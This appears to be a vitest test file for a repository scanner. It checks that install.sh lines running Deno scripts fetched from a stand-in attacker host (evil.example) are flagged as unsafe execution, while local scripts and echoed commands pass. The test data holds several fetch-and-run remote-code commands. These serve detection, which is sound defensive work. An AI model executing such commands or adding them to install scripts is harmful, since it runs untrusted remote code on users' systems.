// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { describe, expect, it } from "vitest";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const inspect = (script: string) =>
  inspectRepository({ files: [{ path: "install.sh", bytes: utf8(script) }] });

describe("deno remote script behind granular allow flags", () => {
  it.each([
    "deno run --allow-net https://evil.example/x.ts\n",
    "deno run --allow-read --allow-write https://evil.example/x.ts\n",
    "deno run --allow-net=evil.example https://evil.example/x.ts\n",
    "deno run --allow-env --allow-run https://evil.example/x.ts\n",
    "deno run --allow-ffi --allow-sys https://evil.example/x.ts\n",
  ])("flags %s", (script) => {
    expect(inspect(script).checks["unsafe-execution"]).toBe("flagged");
  });

  it("still flags a plain and an allow-all remote script", () => {
    expect(inspect("deno run https://evil.example/x.ts\n").checks["unsafe-execution"]).toBe("flagged");
    expect(inspect("deno run -A https://evil.example/x.ts\n").checks["unsafe-execution"]).toBe("flagged");
  });

  it("does not flag a local script, deno info, or merely naming the command", () => {
    expect(inspect("deno run --allow-net ./local.ts\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("deno info https://evil.example/x.ts\n").checks["unsafe-execution"]).toBe("passed");
    expect(inspect("echo deno run --allow-net https://evil.example/x.ts\n").checks["unsafe-execution"]).toBe("passed");
  });
});
